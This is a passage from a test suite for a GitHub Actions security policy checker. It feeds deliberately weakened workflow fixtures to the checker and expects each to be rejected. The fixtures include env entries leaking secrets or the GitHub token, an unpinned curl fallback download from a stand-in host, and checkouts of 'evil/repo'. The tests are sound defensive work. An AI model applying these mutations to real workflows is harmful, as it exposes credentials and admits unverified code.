            throw new Error('Expected actionlint provision step.');
          step.run += '\necho unreviewed';
        },
      ]) {
        expect(
          persistentRunnerPolicyFindings(primaryCiJobFixture(jobId, mutate)),
        ).toContainEqual({
          file: '.github/workflows/ci.yml',
          jobId,
          message:
            jobId === 'fast-checks-statics'
              ? 'fast-checks-statics must provision pinned and checksummed actionlint before fast CI execution'
              : 'fork-smoke must provision pinned and checksummed actionlint before smoke execution',
        });
      }
    },
  );

  describe('pinned actionlint artifact handoff (#4748)', () => {
    const FILE = '.github/workflows/ci.yml';
    const PRODUCER = 'actionlint-artifact';
    const PRODUCER_MESSAGE =
      'actionlint-artifact must retain its exact reviewed no-checkout producer: fixed pinned archive, digest check, run- and attempt-scoped upload';
    const CONSUMERS: Array<[string, string, string, string]> = [
      [
        'fast-checks-shard',
        'fast-checks-shard must provision pinned and checksummed actionlint before its tests',
        'pr-admission, fast-checks-plan, actionlint-artifact',
        'ci.yml fast-checks-shard must be admitted only by a successful, non-legacy fast-checks-plan',
      ],
      [
        'fast-checks-statics',
        'fast-checks-statics must provision pinned and checksummed actionlint before fast CI execution',
        'classify, pr-admission, actionlint-artifact',
        'ci.yml fast-checks-statics must use the exact same-repository pull_request_target guard',
      ],
      [
        'fork-smoke',
        'fork-smoke must provision pinned and checksummed actionlint before smoke execution',
        'actionlint-artifact',
        'fork-smoke must use the exact fork-only pull_request_target guard',
      ],
    ];
    type StepRecord = Record<string, any>;
    const stepsOf = (job: Record<string, unknown>) => job.steps as StepRecord[];
    const stepNamed = (job: Record<string, unknown>, name: string) => {
      const step = stepsOf(job).find((candidate) => candidate.name === name);
      if (!step) throw new Error(`Expected the "${name}" step.`);
      return step;
    };
    const findingsFor = (
      jobId: string,
      mutate: (job: Record<string, unknown>) => void,
    ) =>
      persistentRunnerPolicyFindings(primaryCiJobFixture(jobId, mutate)).filter(
        (finding) => finding.jobId === jobId,
      );

    test('the reviewed producer and all three consumers pass unchanged (false-positive control)', () => {
      for (const [jobId] of [[PRODUCER], ...CONSUMERS]) {
        const job = primaryCiJobFixture(jobId, () => {})[0].document.jobs[
          jobId
        ] as Record<string, unknown>;
        // The job is really there and really is the handoff: a fixture that
        // lost it would make the empty-findings assertion vacuous.
        expect(job).toBeTruthy();
        expect(findingsFor(jobId, () => {})).toEqual([]);
      }
      expect(
        stepNamed(
          primaryCiJobFixture(PRODUCER, () => {})[0].document.jobs[
            PRODUCER
          ] as Record<string, unknown>,
          'Upload verified actionlint archive',
        ).with.overwrite,
      ).toBe(false);
    });

    test.each([
      [
        'a candidate checkout',
        (job: Record<string, unknown>) => {
          stepsOf(job).unshift({
            uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
            with: { 'persist-credentials': false },
          });
        },
      ],
      [
        'a secret reference',
        (job: Record<string, unknown>) => {
          job.env = { TOKEN: `\${{ secrets.NPM_TOKEN }}` };
        },
      ],
      [
        'write permission',
        (job: Record<string, unknown>) => {
          job.permissions = { contents: 'write' };
        },
      ],
      [
        'another archive URL',
        (job: Record<string, unknown>) => {
          stepNamed(
            job,
            'Download and verify pinned actionlint',
          ).env.ACTIONLINT_URL = 'https://example.invalid/actionlint.tar.gz';
        },
      ],
      [
        'another expected digest',
        (job: Record<string, unknown>) => {
          stepNamed(
            job,
            'Download and verify pinned actionlint',
          ).env.ACTIONLINT_SHA256 = '0'.repeat(64);
        },
      ],
      [
        'no digest check',
        (job: Record<string, unknown>) => {
          const step = stepNamed(job, 'Download and verify pinned actionlint');
          const removed = step.run.replace(
            'echo "$ACTIONLINT_SHA256  $archive" | sha256sum --check --status\n',
            '',
          );
          if (removed === step.run) throw new Error('Expected a digest check.');
          step.run = removed;
        },
      ],
      [
        'a fifth download attempt',
        (job: Record<string, unknown>) => {
          const step = stepNamed(job, 'Download and verify pinned actionlint');
          const widened = step.run.replace('-ge 4', '-ge 5');
          if (widened === step.run) throw new Error('Expected four attempts.');
          step.run = widened;
        },
      ],
      [
        'artifact overwrite enabled',
        (job: Record<string, unknown>) => {
          stepNamed(job, 'Upload verified actionlint archive').with.overwrite =
            true;
        },
      ],
      [
        'an attempt-independent artifact name',
        (job: Record<string, unknown>) => {
          stepNamed(job, 'Upload verified actionlint archive').with.name =
            `pinned-actionlint-\${{ github.run_id }}`;
        },
      ],
      [
        'a missing-file upload that does not fail',
        (job: Record<string, unknown>) => {
          stepNamed(job, 'Upload verified actionlint archive').with[
            'if-no-files-found'
          ] = 'ignore';
        },
      ],
      [
        'a widened admission',
        (job: Record<string, unknown>) => {
          job.if = `\${{ always() }}`;
        },
      ],
      [
        'a changed job dependency',
        (job: Record<string, unknown>) => {
          job.needs = ['classify'];
        },
      ],
      [
        'the upload id exposed without validation',
        (job: Record<string, unknown>) => {
          (job.outputs as Record<string, string>)['artifact-id'] =
            `\${{ steps.upload.outputs.artifact-id }}`;
        },
      ],
      [
        'a removed id validation step',
        (job: Record<string, unknown>) => {
          job.steps = stepsOf(job).filter(
            (step) => step.name !== 'Validate uploaded artifact id',
          );
        },
      ],
      [
        'a validation that no longer rejects an empty id',
        (job: Record<string, unknown>) => {
          const step = stepNamed(job, 'Validate uploaded artifact id');
          const weakened = step.run.replace('^[1-9][0-9]*$', '^[0-9]*$');
          if (weakened === step.run) throw new Error('Expected the pattern.');
          step.run = weakened;
        },
      ],
    ])('rejects an actionlint artifact producer with %s', (_name, mutate) => {
      expect(findingsFor(PRODUCER, mutate)).toContainEqual({
        file: FILE,
        jobId: PRODUCER,
        message: PRODUCER_MESSAGE,
      });
    });

    test('a removed producer fails closed on the router inventory', () => {
      const fixture = primaryCiJobFixture('classify', () => {});
      delete (fixture[0].document as { jobs: Record<string, unknown> }).jobs[
        PRODUCER
      ];
      expect(persistentRunnerPolicyFindings(fixture)).toContainEqual({
        file: FILE,
        jobId: PRODUCER,
        message: 'ci.yml pull_request_target router is missing a reviewed job',
      });
    });

    describe.each(CONSUMERS)(
      '%s consumes the artifact',
      (jobId, provisionMessage, needsList, admissionMessage) => {
        const provisionFinding = {
          file: FILE,
          jobId,
          message: provisionMessage,
        };

        test.each([
          [
            'no download step',
            (job: Record<string, unknown>) => {
              job.steps = stepsOf(job).filter(
                (step) => step.name !== 'Download pinned actionlint artifact',
              );
            },
          ],
          [
            'a name-based download instead of the exact artifact id',
            (job: Record<string, unknown>) => {
              const download = stepNamed(
                job,
                'Download pinned actionlint artifact',
              );
              delete download.with['artifact-ids'];
              download.with.name = 'pinned-actionlint';
            },
          ],
          [
            'an artifact id from another job',
            (job: Record<string, unknown>) => {
              stepNamed(job, 'Download pinned actionlint artifact').with[
                'artifact-ids'
              ] = `\${{ needs.fast-checks-plan.outputs.artifact-id }}`;
            },
          ],
          [
            'a caller-controlled run id',
            (job: Record<string, unknown>) => {
              stepNamed(job, 'Download pinned actionlint artifact').with[
                'run-id'
              ] = `\${{ github.event.pull_request.number }}`;
            },
          ],
          [
            'a changed download path',
            (job: Record<string, unknown>) => {
              stepNamed(job, 'Download pinned actionlint artifact').with.path =
                `\${{ runner.temp }}/elsewhere`;
            },
          ],
          [
            'an unpinned download action',
            (job: Record<string, unknown>) => {
              stepNamed(job, 'Download pinned actionlint artifact').uses =
                'actions/download-artifact@v8';
            },
          ],
          [
            'extraction before verification',
            (job: Record<string, unknown>) => {
              const install = stepNamed(job, 'Install pinned actionlint');
              install.run = extractBeforeVerifying(install.run);
            },
          ],
          [
            'a network fallback appended to the install',
            (job: Record<string, unknown>) => {
              stepNamed(job, 'Install pinned actionlint').run +=
                'curl --fail --location --output "$archive" https://example.invalid/actionlint.tar.gz\n';
            },
          ],
          [
            'an install before the download',
            (job: Record<string, unknown>) => {
              const steps = stepsOf(job);
              const download = steps.findIndex(
                (step) => step.name === 'Download pinned actionlint artifact',
              );
              const [removed] = steps.splice(download, 1);
              steps.splice(
                steps.findIndex(
                  (step) => step.name === 'Install pinned actionlint',
                ) + 1,
                0,
                removed,
              );
            },
          ],
        ])('rejects %s', (_name, mutate) => {
          expect(findingsFor(jobId, mutate)).toContainEqual(provisionFinding);
        });

        test('rejects a missing dependency on the producer', () => {
          expect(
            findingsFor(jobId, (job) => {
              job.needs = (
                Array.isArray(job.needs) ? job.needs : [job.needs]
              ).filter((need) => need !== PRODUCER);
            }),
          ).toContainEqual({
            file: FILE,
            jobId,
            message: `${jobId} must need exactly ${needsList} so the pinned actionlint artifact is a declared dependency`,
          });
        });

        test('rejects an admission that does not require the producer to have succeeded', () => {
          const mutated = findingsFor(jobId, (job) => {
            const without = String(job.if).replace(
              `needs.${PRODUCER}.result == 'success' && `,
              '',
            );
            if (without === job.if)
              throw new Error('Expected an explicit producer-success clause.');
            job.if = without;
          });
          expect(mutated).toContainEqual({
            file: FILE,
            jobId,
            message: admissionMessage,
          });
        });
      },
    );

    // The statics and fork-smoke jobs hold the reviewed download through a
    // file- and job-scoped exception, not a download-artifact prefix, so an
    // extra download is an unreviewed action (the shard keeps its separate,
    // pre-existing plan download allowance and is not part of this contract).
    describe.each(['fast-checks-statics', 'fork-smoke'])(
      '%s admits only the exact reviewed download action',
      (jobId) => {
        const PINNED =
          'actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333';
        const DOWNLOAD_NAME = 'Download pinned actionlint artifact';
        const unreviewed = {
          file: FILE,
          jobId,
          message:
            'pull_request_target router jobs must not add unreviewed custom actions',
        };
        const provision = {
          file: FILE,
          jobId,
          message: CONSUMERS.find(([id]) => id === jobId)?.[1],
        };

        test('keeps the canonical download as a positive control', () => {
          const job = primaryCiJobFixture(jobId, () => {})[0].document.jobs[
            jobId
          ] as Record<string, unknown>;
          expect(
            stepsOf(job).filter(
              (step) => step.uses === PINNED && step.name === DOWNLOAD_NAME,
            ),
          ).toHaveLength(1);
          expect(findingsFor(jobId, () => {})).toEqual([]);
        });

        test.each([
          [
            'a differently named same-run name download',
            {
              name: 'Download an unrelated same-run artifact',
              uses: PINNED,
              with: {
                name: 'unrelated-same-run-artifact',
                path: `\${{ runner.temp }}/extra`,
              },
            },
          ],
          [
            'a differently named same-run pattern download',
            {
              name: 'Download every receipt',
              uses: PINNED,
              with: {
                pattern: 'fast-checks-receipt-*',
                path: `\${{ runner.temp }}/extra`,
              },
            },
          ],
          [
            'a differently named cross-run repository download',
            {
              name: 'Download from another run',
              uses: PINNED,
              with: {
                name: 'unrelated',
                'run-id': '1',
                repository: 'other/repo',
                path: `\${{ runner.temp }}/extra`,
              },
            },
          ],
          [
            'an unpinned download under the canonical name',
            {
              name: DOWNLOAD_NAME,
              uses: 'actions/download-artifact@v8',
              with: {
                'artifact-ids': `\${{ needs.actionlint-artifact.outputs.artifact-id }}`,
                path: `\${{ runner.temp }}/actionlint-artifact`,
                'merge-multiple': true,
              },
            },
          ],
        ])('rejects %s as an unreviewed action', (_name, extra) => {
          expect(
            findingsFor(jobId, (job) => {
              stepsOf(job).push(structuredClone(extra));
            }),
          ).toContainEqual(unreviewed);
        });

        test('rejects the canonical download carrying a cross-run route', () => {
          const findings = findingsFor(jobId, (job) => {
            const download = stepNamed(job, DOWNLOAD_NAME);
            download.with['run-id'] = '1';
            download.with.repository = 'other/repo';
          });
          expect(findings).toContainEqual(unreviewed);
          expect(findings).toContainEqual(provision);
        });

        test('rejects a duplicate canonical download step', () => {
          const findings = findingsFor(jobId, (job) => {
            stepsOf(job).push(structuredClone(stepNamed(job, DOWNLOAD_NAME)));
          });
          expect(findings).toContainEqual(provision);
          // Both copies are the exact reviewed step, so the duplicate is
          // refused by the single-download rule, not by the action allowlist.
          expect(findings).not.toContainEqual(unreviewed);
        });
      },
    );

    test('fork-smoke admits exactly the reviewed download and nothing else in the shared namespace', () => {
      // False-positive control: the reviewed download is present and not refused.
      expect(
        findingsFor('fork-smoke', () => {}).map((finding) => finding.message),
      ).not.toContain('fork-smoke must not use shared artifact namespaces');
      // Any other download is refused, and so is any upload.
      for (const extra of [
        {
          uses: 'actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333',
          with: { name: 'ci-fast-verification' },
        },
        {
          uses: 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9',
          with: { name: 'ci-fast-verification' },
        },
      ])
        expect(
          findingsFor('fork-smoke', (job) => {
            stepsOf(job).push(structuredClone(extra));
          }),
        ).toContainEqual({
          file: FILE,
          jobId: 'fork-smoke',
          message: 'fork-smoke must not use shared artifact namespaces',
        });
    });
  });

  test.each([
    'fast-checks',
    'fast-checks-plan',
    'fast-checks-shard',
    'fast-checks-statics',
    'ui-bundle-delta',
    'fork-smoke',
  ])(
    'rejects a credential or whole-github-context reference in %s',
    (jobId) => {
      for (const value of [
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        '${{ secrets.NPM_TOKEN }}',
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        '${{ github.token }}',
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        "${{ github['token'] }}",
        // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
        '${{ toJSON(github) }}',
      ]) {
        const findings = persistentRunnerPolicyFindings(
          primaryCiJobFixture(jobId, (job) => {
            const step = (job.steps as Array<Record<string, unknown>>).find(
              (candidate) => typeof candidate.run === 'string',
            );
            if (!step) throw new Error(`Expected a run step in ${jobId}.`);
            step.env = { ...(step.env as object), LEAK: value };
          }),
        );
        expect(findings, value).toContainEqual({
          file: '.github/workflows/ci.yml',
          jobId,
          message:
            'ci.yml jobs must not reference secrets, the GitHub token, or the whole github context',
        });
      }
    },
  );

  describe('the classify job reads the token only in its push-only verdict step', () => {
    const CREDENTIAL =
      'ci.yml jobs must not reference secrets, the GitHub token, or the whole github context';
    type Step = Record<string, unknown> & { env?: Record<string, string> };
    const verdictStep = (job: Record<string, unknown>) => {
      const step = (job.steps as Step[]).find(
        (candidate) => candidate.id === 'merge-group-verdict',
      );
      if (!step) throw new Error('Expected the merge-group-verdict step.');
      return step;
    };
    const classifyFindings = (mutate: (job: Record<string, unknown>) => void) =>
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('classify', mutate),
      ).filter((finding: { jobId: string }) => finding.jobId === 'classify');

    test('admits the exact checked-in step', () => {
      expect(classifyFindings(() => {})).toEqual([]);
    });

    test.each([
      [
        'the step also runs on merge_group',
        (job: Record<string, unknown>) => {
          delete verdictStep(job).if;
        },
      ],
      [
        'the step stops failing open',
        (job: Record<string, unknown>) => {
          delete verdictStep(job)['continue-on-error'];
        },
      ],
      [
        'the step runs another command',
        (job: Record<string, unknown>) => {
          verdictStep(job).run = 'node scripts/classify-ci-change.mjs';
        },
      ],
      [
        'another classify step reads the token',
        (job: Record<string, unknown>) => {
          const classify = (job.steps as Step[]).find(
            (candidate) => candidate.id === 'classify',
          );
          if (classify)
            classify.env = { ...classify.env, GH_TOKEN: '${{ github.token }}' };
        },
      ],
      [
        'classify also runs on pull_request_target',
        (job: Record<string, unknown>) => {
          job.if = '${{ always() }}';
        },
      ],
    ])('rejects the token when %s', (_name, mutate) => {
      expect(classifyFindings(mutate)).toContainEqual({
        file: '.github/workflows/ci.yml',
        jobId: 'classify',
        message: CREDENTIAL,
      });
    });

    const OVERRIDE =
      'base-controlled PR job permission overrides must declare only permissions: { contents: read }';

    test('declares exactly contents: read and actions: read on the push-only job', () => {
      const [{ document }] = primaryCiJobFixture('classify', () => {});
      expect(document.jobs.classify.permissions).toEqual({
        contents: 'read',
        actions: 'read',
      });
    });

    test.each([
      [
        'actions is writable',
        (job: Record<string, unknown>) => {
          job.permissions = { contents: 'read', actions: 'write' };
        },
      ],
      [
        'another scope is added',
        (job: Record<string, unknown>) => {
          job.permissions = {
            contents: 'read',
            actions: 'read',
            statuses: 'write',
          };
        },
      ],
      [
        'the job also runs on pull_request_target',
        (job: Record<string, unknown>) => {
          job.if = "${{ github.event_name != 'merge_group' }}";
        },
      ],
    ])('rejects the actions grant when %s', (_name, mutate) => {
      expect(classifyFindings(mutate)).toContainEqual({
        file: '.github/workflows/ci.yml',
        jobId: 'classify',
        message: OVERRIDE,
      });
    });
  });

  test('classifies credential expressions without flagging ordinary github reads', () => {
    for (const expression of [
      ' secrets.NPM_TOKEN ',
      ' github.token ',
      " github [ 'token' ] ",
      ' github["token"] ',
      ' toJSON(github) ',
      " format('{0}', github) ",
    ])
      expect(expressionReadsCredential(expression), expression).toBe(true);
    for (const expression of [
      ' github.event.pull_request.head.sha ',
      " github.event_name == 'merge_group' ",
      ' github.repository ',
      " github['event_name'] ",
      " 'kontourai/.github' ",
      ' toJSON(github.event.pull_request.labels) ',
    ])
      expect(expressionReadsCredential(expression), expression).toBe(false);
  });

  test('keeps the cold Home browser job off pull-request executions', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('ui-first-paint', (job) => {
          job.if = "github.event_name != 'push'";
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'ui-first-paint',
      message:
        'Cold Home first paint must retain its reviewed merge-group runner, read-only permissions and step-scoped token',
    });
  });

  test('rejects putting the first-paint token at job scope', () => {
    const findings = persistentRunnerPolicyFindings(
      primaryCiJobFixture('ui-first-paint', (job) => {
        job.env = { GITHUB_TOKEN: `\${{ github.token }}` };
      }),
    );
    expect(findings).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'ui-first-paint',
      message:
        'ci.yml jobs must not reference secrets, the GitHub token, or the whole github context',
    });
  });

  test('pins manual Cold Home A/A to its reviewed workflow', () => {
    const file = '.github/workflows/first-paint-aa.yml';
    const workflow = readWorkflowDocuments().find(
      (entry) => entry.file === file,
    );
    if (!workflow?.document || typeof workflow.document !== 'object') {
      throw new Error('Expected the Cold Home A/A workflow');
    }
    expect(persistentRunnerPolicyFindings([workflow])).toEqual([]);
    expect(
      persistentRunnerPolicyFindings([
        {
          ...workflow,
          document: {
            ...workflow.document,
            permissions: { contents: 'write' },
          },
        },
      ]),
    ).toContainEqual({
      file,
      jobId: 'aa',
      message:
        'Cold Home A/A must retain its reviewed dispatch-only hosted topology and read-only permissions',
    });
  });

  describe('ui-bundle-delta report job (#1703)', () => {
    type Step = Record<string, unknown> & {
      name?: string;
      env?: Record<string, string>;
      with?: Record<string, unknown>;
    };
    const steps = (job: Record<string, unknown>) => job.steps as Step[];
    const report = (job: Record<string, unknown>) =>
      steps(job).find((step) => step.name === 'Report UI entry bundle delta');

    test.each([
      [
        'a merge_group trigger',
        (job: Record<string, unknown>) => {
          job.if = `\${{ github.event_name == 'merge_group' || (github.event_name == 'pull_request_target' && github.event.pull_request.head.repo.full_name == github.repository) }}`;
        },
        'ui-bundle-delta must use the exact same-repository pull_request_target guard (no merge_group)',
      ],
      [
        'job-level continue-on-error',
        (job: Record<string, unknown>) => {
          job['continue-on-error'] = true;
        },
        'ui-bundle-delta is report-only by exiting zero, never by continue-on-error',
      ],
      [
        'step-level continue-on-error',
        (job: Record<string, unknown>) => {
          const step = report(job);
          if (step) step['continue-on-error'] = true;
        },
        'ui-bundle-delta is report-only by exiting zero, never by continue-on-error',
      ],
      [
        'a different base',
        (job: Record<string, unknown>) => {
          const step = report(job);
          if (step?.env) step.env.STATION_UI_BUNDLE_DELTA_BASE = 'origin/main';
        },
        'ui-bundle-delta must measure against the pull-request base sha',
      ],
      [
        'a concurrency group without the head sha',
        (job: Record<string, unknown>) => {
          job.concurrency = {
            // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
            group: 'ui-bundle-delta-${{ github.event.pull_request.number }}',
            'cancel-in-progress': true,
          };
        },
        'ui-bundle-delta concurrency must key on the pull-request head sha',
      ],
      [
        'persisted checkout credentials',
        (job: Record<string, unknown>) => {
          const checkout = steps(job).find((step) =>
            String(step.uses).startsWith('actions/checkout@'),
          );
          if (checkout?.with) checkout.with['persist-credentials'] = true;
        },
        'ui-bundle-delta must check out once, with full history and persist-credentials: false',
      ],
      [
        'a checkout of another repository',
        (job: Record<string, unknown>) => {
          const checkout = steps(job).find((step) =>
            String(step.uses).startsWith('actions/checkout@'),
          );
          if (checkout?.with) checkout.with.repository = 'evil/repo';
        },
        'ui-bundle-delta must check out exactly the pull-request head repository and sha',
      ],
      [
        'a checkout of another ref',
        (job: Record<string, unknown>) => {
          const checkout = steps(job).find((step) =>
            String(step.uses).startsWith('actions/checkout@'),
          );
          if (checkout?.with) checkout.with.ref = 'refs/heads/attacker';
        },
        'ui-bundle-delta must check out exactly the pull-request head repository and sha',
      ],
      [
        'a secrets reference',
        (job: Record<string, unknown>) => {
          const step = report(job);
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          if (step?.env) step.env.TOKEN = '${{ secrets.NPM_TOKEN }}';
        },
        'ci.yml jobs must not reference secrets, the GitHub token, or the whole github context',
      ],
      [
        'a GitHub token reference',
        (job: Record<string, unknown>) => {
          const step = report(job);
          // biome-ignore lint/suspicious/noTemplateCurlyInString: literal GitHub expression.
          if (step?.env) step.env.GH_TOKEN = '${{ github.token }}';
        },
        'ci.yml jobs must not reference secrets, the GitHub token, or the whole github context',
      ],
      [
        'an extra shell command',
        (job: Record<string, unknown>) => {
          steps(job).push({ name: 'Extra', run: 'npm run build:ui' });
        },
        'pull_request_target router jobs must not add unreviewed shell execution',
      ],
    ])('rejects %s', (_name, mutate, message) => {
      expect(
        persistentRunnerPolicyFindings(
          primaryCiJobFixture('ui-bundle-delta', mutate),
        ),
      ).toContainEqual({
        file: '.github/workflows/ci.yml',
        jobId: 'ui-bundle-delta',
        message,
      });
    });
  });

  test('rejects an OR tautology in a persistent pull_request_target skip guard', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    document.jobs.classify.if = `\${{ github.event_name != 'pull_request_target' || true }}`;

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'classify',
      message:
        'persistent ci.yml jobs must use the exact reviewed pull_request_target skip guard',
    });
  });

  test.each([
    `\${{ secrets }}`,
    `\${{ secrets['FORK_TOKEN'] }}`,
    `\${{ toJSON(secrets) }}`,
  ])('rejects semantic secret reference %s in a PR-target job', (secret) => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          forkSmoke.env = { TOKEN: secret };
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message: 'fork-smoke must not reference secrets',
    });
  });

  test('rejects secret expressions in PR-target workflow and reusable inputs', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/desktop-rust.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in desktop Rust workflow.');
    const document = structuredClone(workflow.document) as {
      env?: Record<string, unknown>;
      jobs: Record<string, Record<string, unknown>>;
    };
    document.env = { TOKEN: `\${{ toJSON(secrets) }}` };
    document.jobs['desktop-rust'].with = {
      TOKEN: `\${{ secrets['FORK_TOKEN'] }}`,
    };

    const findings = persistentRunnerPolicyFindings([
      { file: workflow.file, document },
    ]);
    expect(findings).toContainEqual({
      file: '.github/workflows/desktop-rust.yml',
      jobId: 'workflow',
      message: 'base-controlled PR workflows must not expose secrets',
    });
    expect(findings).toContainEqual({
      file: '.github/workflows/desktop-rust.yml',
      jobId: 'desktop-rust',
      message: 'base-controlled PR jobs must not expose secrets',
    });
  });

  test.each([
    [
      'workflow write permission',
      (document: {
        permissions?: Record<string, unknown>;
        jobs: Record<string, Record<string, unknown>>;
      }) => {
        document.permissions = { contents: 'write' };
      },
      'workflow',
      'base-controlled PR workflows must declare only permissions: { contents: read }',
    ],
    [
      'job write and id-token permissions',
      (document: {
        permissions?: Record<string, unknown>;
        jobs: Record<string, Record<string, unknown>>;
      }) => {
        document.jobs['desktop-rust'].permissions = {
          contents: 'write',
          'id-token': 'write',
        };
      },
      'desktop-rust',
      'base-controlled PR job permission overrides must declare only permissions: { contents: read }',
    ],
  ])(
    'rejects %s on a base-controlled PR workflow',
    (_name, mutate, jobId, message) => {
      const workflow = readWorkflowDocuments().find(
        ({ file }) => file === '.github/workflows/desktop-rust.yml',
      );
      if (!workflow)
        throw new Error('Expected the checked-in desktop Rust workflow.');
      const document = structuredClone(workflow.document) as {
        permissions?: Record<string, unknown>;
        jobs: Record<string, Record<string, unknown>>;
      };
      mutate(document);

      expect(
        persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
      ).toContainEqual({
        file: '.github/workflows/desktop-rust.yml',
        jobId,
        message,
      });
    },
  );

  test.each([
    [
      'tautological dispatch condition',
      `\${{ true || github.event_name == 'workflow_dispatch' }}`,
    ],
    [
      'different step identity',
      `\${{ github.event_name == 'workflow_dispatch' }}`,
    ],
  ])('rejects secret step exemption with %s', (_name, condition) => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ecosystem-packaging.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in ecosystem packaging workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    const secretStep = (
      document.jobs['exercise-clean-macos'].steps as Array<
        Record<string, unknown>
      >
    ).find((step) => step.name === 'Owner-gated external publish boundary');
    if (!secretStep) throw new Error('Expected owner publish step.');
    secretStep.if = condition;
    if (_name === 'different step identity') secretStep.name = 'Different step';

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ecosystem-packaging.yml',
      jobId: 'exercise-clean-macos',
      message: 'base-controlled PR jobs must not expose secrets',
    });
  });

  test('rejects every candidate-controlled pull_request workflow, even on hosted runners', () => {
    expect(
      persistentRunnerPolicyFindings([
        {
          file: '.github/workflows/candidate.yml',
          document: {
            on: { pull_request: {} },
            jobs: { hosted: { 'runs-on': 'ubuntu-22.04', steps: [] } },
          },
        },
      ]),
    ).toContainEqual({
      file: '.github/workflows/candidate.yml',
      jobId: 'workflow',
      message:
        'candidate-controlled pull_request workflows are prohibited; use the reviewed pull_request_target topology',
    });
  });

  test.each([
    [
      'a pull-request head checkout',
      (job: Record<string, unknown> & { steps: unknown[] }) => {
        job.steps.unshift({
          uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1',
          with: {
            'persist-credentials': false,
            repository:
              "${{ github.event_name == 'pull_request_target' && github.event.pull_request.head.repo.full_name || github.repository }}",
            ref: "${{ github.event_name == 'pull_request_target' && github.event.pull_request.head.sha || github.sha }}",
          },
        });
      },
    ],
    [
      'a second shell step',
      (job: Record<string, unknown> & { steps: unknown[] }) => {
        job.steps.push({ run: 'node head/script.mjs' });
      },
    ],
    [
      'a wider permission',
      (job: Record<string, unknown>) => {
        job.permissions = { contents: 'read', 'pull-requests': 'write' };
      },
    ],
    [
      'a self-hosted runner',
      (job: Record<string, unknown>) => {
        job['runs-on'] = 'self-hosted';
      },
    ],
  ])('refuses the agent context budget workflow with %s', (_label, mutate) => {
    const file = '.github/workflows/agent-context-budget.yml';
    const workflow = readWorkflowDocuments().find(
      (candidate) => candidate.file === file,
    );
    if (!workflow)
      throw new Error('Expected the agent context budget workflow.');

    expect(persistentRunnerPolicyFindings([workflow])).toEqual([]);

    const mutated = structuredClone(workflow.document) as {
      jobs: { budget: Record<string, unknown> & { steps: unknown[] } };
    };
    mutate(mutated.jobs.budget);
    expect(
      persistentRunnerPolicyFindings([{ ...workflow, document: mutated }]),
    ).toContainEqual({
      file,
      jobId: 'budget',
      message:
        'agent-context-budget must keep its exact no-checkout topology: one shell step, no actions, no secrets, contents: read, hosted ubuntu-22.04',
    });
  });

  test('admits only the exact read-only hosted PR: Secret scan pull_request workflow', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/secret-scan.yml',
    );
    if (!workflow) throw new Error('Expected the PR: Secret scan workflow.');

    expect(persistentRunnerPolicyFindings([workflow])).toEqual([]);

    const widened = structuredClone(workflow.document) as {
      permissions: { contents: string };
    };
    widened.permissions.contents = 'write';
    expect(
      persistentRunnerPolicyFindings([{ ...workflow, document: widened }]),
    ).toContainEqual({
      file: '.github/workflows/secret-scan.yml',
      jobId: 'workflow',
      message:
        'candidate-controlled pull_request workflows are prohibited; use the reviewed pull_request_target topology',
    });
  });

  test.each([
    (job: Record<string, unknown>) => {
      job.permissions = { contents: 'read', 'pull-requests': 'write' };
    },
    (job: Record<string, unknown>) => {
      job.steps = [{ run: 'node candidate-policy.mjs' }];
    },
    (job: Record<string, unknown>) => {
      job.if = 'always()';
    },
  ])('rejects widened conflict admission authority', (mutate) => {
    const findings = persistentRunnerPolicyFindings(
      primaryCiJobFixture('pr-admission', mutate),
    );
    expect(findings).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'pr-admission',
      message:
        'base-controlled PR job permission overrides must declare only permissions: { contents: read }',
    });
  });

  test.each([
    (job: Record<string, unknown>) => {
      job.needs = [];
    },
    (job: Record<string, unknown>) => {
      job.if = 'always()';
    },
    (job: Record<string, unknown>) => {
      job.steps = [{ run: 'node candidate-policy.mjs' }];
    },
  ])('rejects widened trusted delivery planning authority', (mutate) => {
    const findings = persistentRunnerPolicyFindings(
      primaryCiJobFixture('delivery-plan', mutate),
    );
    expect(findings).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'delivery-plan',
      message:
        'delivery routing must retain its exact reviewed trusted-policy checkout, diff and admission topology',
    });
  });

  test.each([
    (document: {
      jobs: Record<
        string,
        {
          steps: Array<{ with?: Record<string, unknown>; run?: string }>;
          if?: string;
        }
      >;
      permissions: Record<string, string>;
